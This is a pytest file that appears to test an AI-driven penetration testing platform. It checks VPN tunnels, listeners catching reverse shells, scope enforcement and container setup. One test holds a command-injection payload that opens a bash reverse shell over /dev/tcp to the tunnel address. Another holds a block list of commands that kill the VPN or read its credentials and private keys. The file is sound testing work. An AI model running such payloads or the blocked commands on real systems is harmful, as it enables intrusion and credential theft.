import asyncio

import pytest
from redcell_core.bus import Bus
from redcell_core.db import session_scope
from redcell_core.engine import execution as execution_mod
from redcell_core.engine.execution import LocalDockerBackend, RemoteDockerBackend, SimBackend
from redcell_core.engine.run import vpn as run_vpn
from redcell_core.engine.runner import LiveRunner
from redcell_core.engine.vpn import VpnSpec, VpnTunnel
from redcell_core.repositories import chat as chat_repo
from redcell_core.repositories import events as events_repo
from redcell_core.repositories import ids
from redcell_core.repositories import listeners as listeners_repo
from redcell_core.repositories import runs as runs_repo
from redcell_core.repositories import sessions as sessions_repo
from redcell_core.repositories import shells as shells_repo
from redcell_core.repositories import vpn_profiles as vpn_repo
from redcell_core.vpn import parse
from test_vpn_tunnel import PASSWORD, FakeContainer, _ovpn_spec

OVPN = "client\ndev tun\nremote edge.example 1337\nauth-user-pass\n<ca>\nX\n</ca>\n"


class FakeBackend(FakeContainer):
    def __init__(self, **kw):
        super().__init__(**kw)
        self.started = False
        self.streams = []

    async def start(self, on_status=None):
        self.started = True

    async def close(self):
        return None

    async def stage_file(self, path, data):
        return None

    async def read_file(self, path):
        return None

    async def file_exists(self, path):
        return False

    async def open_stream(self, argv):
        stream = _Stream([b"LISTENING 9001\n", b"CONNECT 10.10.10.40:51234\n"])
        self.streams.append(argv)
        return stream


class _Reader:
    def __init__(self, chunks):
        self._chunks = list(chunks)

    async def read(self, n):
        await asyncio.sleep(0)
        return self._chunks.pop(0) if self._chunks else b""


class _Stream:
    def __init__(self, err):
        self.stdout = _Reader([b"uid=0(root)\n"])
        self.stderr = _Reader(err)
        self.stdin = None
        self.closed = False

    async def wait(self):
        return 0

    def close(self):
        self.closed = True


class _Bus:
    async def publish(self, channel, data):
        pass

    async def publish_json(self, channel, payload):
        pass

    async def subscribe(self, channel):
        if False:
            yield ""


def _connected_runner(backend=None) -> LiveRunner:
    r = LiveRunner(_Bus(), ids.new_id("run-vpn"))
    r.session_id = ids.new_id("ses-vpn")
    r.backend = backend or FakeBackend()
    spec = _ovpn_spec()
    r._vpn_spec = spec
    t = VpnTunnel(r.backend, spec)
    t.status = "connected"
    t.tunnel_ip = "10.10.14.7"
    t.routes = ["10.10.10.0/23", "10.129.0.0/16"]
    r._vpn = t
    r._vpn_event().set()
    return r


def _capture(r):
    seen = []

    async def fake_event(source, typ, text):
        seen.append((source, typ, text))

    r._event = fake_event
    return seen


async def _seed_session(proxy_id=None, with_vpn=True):
    parsed = parse(OVPN, username="operator", password=PASSWORD)
    async with session_scope() as s:
        prof = None
        if with_vpn:
            prof = await vpn_repo.create(s, name="htb", kind=parsed.kind, config=parsed.config,
                                         summary=parsed.summary, username=parsed.username, password=parsed.password)
        ses = await sessions_repo.create(s, {"name": "vpn-run", "client": "C", "scope": ["10.10.10.0/23"],
                                             "targets": ["10.10.10.40"], "proxy_id": proxy_id,
                                             "vpn_profile_id": prof.id if prof else None})
        run = await runs_repo.create(s, {"session_id": ses.id, "name": "r", "status": "running",
                                         "phase": "Recon", "model": "m"})
        await sessions_repo.set_active_run(s, ses.id, run.id)
    return ses.id, run.id, (prof.id if prof else None)


async def _cleanup(sid, rid, vid):
    from redcell_core.models import Agent, ChatMessage, Event, Run, Session, VpnProfile
    from sqlalchemy import delete
    async with session_scope() as s:
        for m in (Agent, ChatMessage, Event):
            await s.execute(delete(m).where(m.run_id == rid))
        await s.execute(delete(Run).where(Run.session_id == sid))
        await s.execute(delete(Session).where(Session.id == sid))
        if vid:
            await s.execute(delete(VpnProfile).where(VpnProfile.id == vid))


def test_callbacks_use_the_tunnel_address():
    r = _connected_runner()
    assert r._listener_lhost_lport(9001) == ("10.10.14.7", "9001")
    assert "10.10.14.7" in r._callback_hosts()


async def test_tunnel_callback_address_is_not_a_scope_violation():
    r = _connected_runner()
    r.scope = ["10.10.10.0/23"]
    r.kind = "network"
    from redcell_core.engine.kinds import get_kind
    r._kindspec = get_kind("network")

    async def judge(command, suspects):
        return False

    r._llm_scope_judge = judge
    _capture(r)
    payload = "curl 'http://10.10.10.40/ping?ip=;bash -c \"bash -i >& /dev/tcp/10.10.14.7/9001 0>&1\"'"
    assert await r._command_scope_block(payload) is None
    blocked = await r._command_scope_block("curl http://10.20.30.40/")
    assert blocked and "10.20.30.40" in blocked["error"]


async def test_listener_runs_inside_the_container_and_catches_through_the_tunnel():
    sid, rid, vid = await _seed_session()
    backend = FakeBackend()
    r = _connected_runner(backend)
    r.session_id, r.run_id = sid, rid
    seen = _capture(r)

    async def phase(p):
        return p

    r._advance_phase = phase
    try:
        res = await r._start_listener(9001)
        assert res["callback"] == "10.10.14.7:9001"
        assert res["status"] == "listening"
        for _ in range(100):
            if any("caught reverse shell" in t for _, _, t in seen):
                break
            await asyncio.sleep(0.01)
        assert backend.streams and backend.streams[0][:2] == ["python3", "-c"] and backend.streams[0][-1] == "9001"
        assert any("from 10.10.10.40:51234 on 10.10.14.7:9001" in t for _, _, t in seen)
        async with session_scope() as s:
            shells = await shells_repo.list_for_session(s, sid, kind="reverse")
            listeners = await listeners_repo.list_for_session(s, sid)
        assert shells and shells[0].remote_addr == "10.10.10.40:51234"
        assert listeners[0].bind == "0.0.0.0:9001"
    finally:
        for t in r._listener_tasks:
            t.cancel()
        await _cleanup(sid, rid, vid)


async def test_listener_ports_outside_the_callback_range_work_and_ngrok_is_refused():
    r = _connected_runner()
    res = await r._start_listener(9001, method="ngrok")
    assert "tunnel address 10.10.14.7" in res["error"]
    res = await r._start_listener(70000)
    assert "not a valid TCP port" in res["error"]


async def test_pivot_dials_back_to_the_tunnel_address(monkeypatch):
    sid, rid, vid = await _seed_session()
    r = _connected_runner()
    r.session_id = sid
    captured = {}

    class FakePivot:
        def __init__(self, backend, bus, callback):
            captured["callback"] = callback

        async def open(self, shell_id):
            return {"ok": False, "detail": "test"}

    from redcell_core.engine import pivot as pivot_mod
    monkeypatch.setattr(pivot_mod, "PivotManager", FakePivot)
    _capture(r)
    try:
        async with session_scope() as s:
            sh = await shells_repo.create(s, {"session_id": sid, "kind": "reverse", "label": "x", "status": "running",
                                              "host": "10.10.10.40", "pty": True})
        await r._open_pivot(sh.id)
        assert captured["callback"] == "10.10.14.7"
    finally:
        await _cleanup(sid, rid, vid)


async def test_commands_that_stop_or_reroute_the_vpn_are_blocked():
    r = _connected_runner()
    seen = _capture(r)
    for cmd in ("pkill openvpn", "killall -9 openvpn", "wg-quick down rcwg0", "ip link del rcvpn0",
                "ip route flush table main", "ip route del default", "cat /run/rcvpn/auth",
                "wg showconf rcwg0", "wg show rcwg0 private-key"):
        res = await r._exec(cmd)
        assert res.exit_code == 1 and "blocked" in res.output, cmd
    assert sum(1 for s, _, _ in seen if s == "vpn") == 9
    ok = await r._exec("nmap -sV 10.10.10.40")
    assert ok.exit_code == 0


async def test_commands_wait_while_the_tunnel_is_down_and_never_run(monkeypatch):
    monkeypatch.setattr(run_vpn, "GATE_WAIT", 0.05)
    backend = FakeBackend()
    r = _connected_runner(backend)
    r._vpn_event().clear()
    before = len(backend.scripts)
    res = await r._exec("curl http://10.10.10.40/")
    assert res.exit_code == 1 and "no traffic left outside the tunnel" in res.output
    assert len(backend.scripts) == before

    async def reopen():
        await asyncio.sleep(0.01)
        r._vpn_event().set()

    monkeypatch.setattr(run_vpn, "GATE_WAIT", 2)
    asyncio.create_task(reopen())
    res = await r._exec("curl http://10.10.10.40/")
    assert res.exit_code == 0


async def test_vpn_note_reaches_orchestrator_and_run_facts():
    r = _connected_runner()
    msgs = r._orchestrator_preamble()
    note = next(m["content"] for m in msgs if "VPN tunnel is connected" in m["content"])
    assert "10.10.14.7" in note and "rcvpn0" in note and "10.129.0.0/16" in note
    facts = r._vpn_facts()
    assert facts["tunnel_ip"] == "10.10.14.7" and facts["status"] == "connected"


async def _run_live(rid, backend):
    from redcell_core.config import settings as _s
    _s.checkpoint_enabled = False
    bus = Bus("redis://127.0.0.1:1")
    await bus.connect()
    runner = LiveRunner(bus, rid)

    class NeverLLM:
        cfg = None
        fallbacks: list = []

        async def complete(self, *a, **k):
            raise AssertionError("the model must not be called when the VPN fails")

    runner.llm = NeverLLM()
    runner.backend = backend
    await asyncio.wait_for(runner.run(), timeout=60)
    return runner


def _fast_tunnels(monkeypatch):
    orig_init = VpnTunnel.__init__

    def fast_init(self, *a, **k):
        k.setdefault("poll", 0.0)
        orig_init(self, *a, **k)

    monkeypatch.setattr(VpnTunnel, "__init__", fast_init)


async def test_run_fails_before_tools_when_the_vpn_rejects_credentials(monkeypatch):
    _fast_tunnels(monkeypatch)
    sid, rid, vid = await _seed_session()
    backend = FakeBackend(mode="auth")
    try:
        await _run_live(rid, backend)
        async with session_scope() as s:
            run = await runs_repo.get(s, rid)
            chat = await chat_repo.list_for_run(s, rid)
            events = await events_repo.list_for_run(s, rid)
            ses = await sessions_repo.get(s, sid)
            prof = await vpn_repo.get(s, vid)
        assert run.status == "failed"
        assert len(chat) == 1
        assert chat[0].text.startswith("The run stopped before any tool ran because the VPN did not connect.")
        assert "rejected the username or password" in chat[0].text
        assert PASSWORD not in chat[0].text
        assert any(e.source == "vpn" and "VPN failed" in e.text for e in events)
        assert ses.vpn_state["status"] == "failed"
        assert prof.status == "failed" and "AUTH_FAILED" in prof.last_error
        assert not any("nmap" in sc for sc in backend.scripts)
        assert any("rm -rf /run/rcvpn" in sc for sc in backend.scripts)
    finally:
        await _cleanup(sid, rid, vid)


async def test_run_with_a_missing_client_names_the_image_update(monkeypatch):
    sid, rid, vid = await _seed_session()
    try:
        await _run_live(rid, FakeBackend(client=False))
        async with session_scope() as s:
            chat = await chat_repo.list_for_run(s, rid)
        assert "does not include the OpenVPN client" in chat[0].text and "1.3.0" in chat[0].text
    finally:
        await _cleanup(sid, rid, vid)


async def test_connect_saves_state_and_dropped_tunnel_reconnects_or_fails_loudly(monkeypatch):
    monkeypatch.setattr(run_vpn, "RECONNECT_BACKOFF", (0.0, 0.0, 0.0))
    sid, rid, vid = await _seed_session()
    backend = FakeBackend()
    r = LiveRunner(_Bus(), rid)
    r.session_id, r.backend = sid, backend
    seen = _capture(r)
    posted = []

    async def post(text):
        posted.append(text)
        return {"sent": True}

    r._message_operator = post
    try:
        async with session_scope() as s:
            ses = await sessions_repo.get(s, sid)
            await r._load_vpn(s, ses, None)
        _fast_tunnels(monkeypatch)
        await r._connect_vpn()
        assert r._vpn_connected()
        async with session_scope() as s:
            ses = await sessions_repo.get(s, sid)
            prof = await vpn_repo.get(s, vid)
        assert ses.vpn_state["status"] == "connected" and ses.vpn_state["tunnel_ip"] == "10.10.14.7"
        assert prof.status == "connected" and prof.tunnel_ip == "10.10.14.7"
        assert any("VPN connected: OpenVPN on rcvpn0, tunnel address 10.10.14.7" in t for _, _, t in seen)

        backend.alive = False
        res = await r._vpn_recover("the OpenVPN client stopped")
        assert res["ok"] and r._vpn_event().is_set()
        assert any("VPN tunnel dropped (the OpenVPN client stopped)" in t for _, _, t in seen)
        assert any(t.startswith("VPN reconnected") for _, _, t in seen)

        backend.mode = "auth"
        backend.alive = False
        res = await r._vpn_recover("rcvpn0 is gone")
        assert not res["ok"]
        assert not r._vpn_event().is_set()
        assert posted and "could not be reconnected" in posted[-1]
        async with session_scope() as s:
            ses = await sessions_repo.get(s, sid)
        assert ses.vpn_state["status"] == "failed"
        backend.mode = "ok"
        res = await r._vpn_recover("operator asked to reconnect", manual=True)
        assert res["ok"] and r._vpn_connected()
        await r._disconnect_vpn()
        async with session_scope() as s:
            ses = await sessions_repo.get(s, sid)
        assert ses.vpn_state["status"] == "disconnected"
    finally:
        for t in r._listener_tasks:
            t.cancel()
        await _cleanup(sid, rid, vid)


async def test_simulation_backend_skips_the_vpn():
    sid, rid, vid = await _seed_session()
    r = LiveRunner(_Bus(), rid)
    r.session_id, r.backend = sid, SimBackend()
    seen = _capture(r)
    try:
        async with session_scope() as s:
            await r._load_vpn(s, await sessions_repo.get(s, sid), None)
        await r._connect_vpn()
        assert r._vpn is None and r._vpn_skipped
        assert any("simulation mode" in t for _, _, t in seen)
        assert await r._vpn_gate("pkill openvpn") is None
    finally:
        await _cleanup(sid, rid, vid)


async def test_a_proxy_and_a_vpn_together_or_a_missing_profile_stop_the_run():
    r = LiveRunner(_Bus(), "run-x")

    class Ses:
        vpn_profile_id = "vpn-missing"
        kind = "network"

    async with session_scope() as s:
        await r._load_vpn(s, Ses(), "http://proxy:8080")
        assert "both an egress proxy and a VPN" in r._vpn_missing
        r._vpn_missing = None
        await r._load_vpn(s, Ses(), None)
        assert "no longer exists" in r._vpn_missing
        Ses.kind = "mobile"
        await r._load_vpn(s, Ses(), None)
        assert "mobile" in r._vpn_missing


class _SSHResult:
    def __init__(self, status=0, out=""):
        self.exit_status = status
        self.stdout = out
        self.stderr = ""


class _Stdin:
    def __init__(self):
        self.data = b""
        self.eof = False

    def write(self, d):
        self.data += d

    def write_eof(self):
        self.eof = True


class _Proc:
    def __init__(self):
        self.stdin = _Stdin()

    async def wait(self):
        return _SSHResult()


class _Conn:
    def __init__(self):
        self.commands = []
        self.procs = []

    def is_closed(self):
        return False

    async def run(self, cmd, check=False, errors=None):
        self.commands.append(cmd)
        if "docker image inspect" in cmd or "command -v docker" in cmd:
            return _SSHResult(0)
        return _SSHResult(0, "")

    async def create_process(self, cmd, encoding=None, stderr=None, errors=None):
        self.commands.append(cmd)
        p = _Proc()
        self.procs.append(p)
        return p

    def close(self):
        self.closed = True

    async def wait_closed(self):
        return None


async def test_remote_container_gets_vpn_capabilities_and_secrets_stay_in_the_container():
    conn = _Conn()
    b = RemoteDockerBackend("203.0.113.9", "root", password="pw", image="kali:x", name="redcell-exec-s1",
                            vpn="wireguard")
    b._conn = conn
    await b.start()
    run_cmd = next(c for c in conn.commands if c.startswith("docker run"))
    assert "'--cap-add' 'NET_ADMIN'" in run_cmd and "'--device' '/dev/net/tun'" in run_cmd
    assert "src_valid_mark=1" in run_cmd and "--network" not in run_cmd
    await b.write_secret("/run/rcvpn/rcwg0.conf", b"[Interface]\nPrivateKey = k\n")
    cmd = conn.commands[-1]
    assert cmd.startswith("docker exec -i redcell-exec-s1 sh -c") and "umask 077" in cmd and "chmod 600" in cmd
    assert b"PrivateKey" not in cmd.encode()
    assert conn.procs[-1].stdin.data.startswith(b"[Interface]") and conn.procs[-1].stdin.eof
    await b.destroy()
    assert any("docker rm -f redcell-exec-s1" in c for c in conn.commands)


async def test_remote_container_without_vpn_keeps_host_networking():
    conn = _Conn()
    b = RemoteDockerBackend("203.0.113.9", "root", password="pw", image="kali:x", name="redcell-exec-s2")
    b._conn = conn
    await b.start()
    run_cmd = next(c for c in conn.commands if c.startswith("docker run"))
    assert "'--network' 'host'" in run_cmd and "NET_ADMIN" not in run_cmd


async def test_local_container_flags(monkeypatch):
    calls = []

    async def fake_docker(self, *args, check=True):
        calls.append(args)

    async def present(self):
        return True

    monkeypatch.setattr(LocalDockerBackend, "_docker", fake_docker)
    monkeypatch.setattr(LocalDockerBackend, "_image_present", present)
    await LocalDockerBackend("kali:x", name="n1", vpn="openvpn").start()
    await LocalDockerBackend("kali:x", name="n2").start()
    vpn_run, plain_run = [c for c in calls if c[0] == "run"]
    assert "NET_ADMIN" in vpn_run and "/dev/net/tun" in vpn_run and "host" not in vpn_run
    assert vpn_run[vpn_run.index("--device") + 1] == "/dev/net/tun"
    assert plain_run[plain_run.index("--network") + 1] == "host"


def test_build_backend_threads_the_vpn_kind(monkeypatch):
    monkeypatch.setattr(execution_mod.settings, "run_mode", "live")

    class Srv:
        host = "203.0.113.9"
        username = "root"

    local = execution_mod.build_backend(name="x", vpn="openvpn")
    remote = execution_mod.build_backend(server=Srv(), server_secret="pw", name="x", vpn="wireguard")
    assert isinstance(local, LocalDockerBackend) and local.vpn == "openvpn"
    assert isinstance(remote, RemoteDockerBackend) and remote.vpn == "wireguard"


def test_vpn_spec_secrets_include_keys():
    spec = VpnSpec(profile_id="p", name="n", kind="wireguard",
                   config="[Interface]\nPrivateKey = abcdefghijkl\n[Peer]\nPresharedKey = mnopqrstuv\n")
    assert set(spec.secrets()) >= {"abcdefghijkl", "mnopqrstuv"}
    assert spec.uses_credentials is False


async def test_database_refuses_a_session_with_both_a_proxy_and_a_vpn():
    from sqlalchemy.exc import IntegrityError
    with pytest.raises(IntegrityError):
        async with session_scope() as s:
            await sessions_repo.create(s, {"name": "both", "client": "C", "proxy_id": "px-1",
                                           "vpn_profile_id": "vpn-1"})
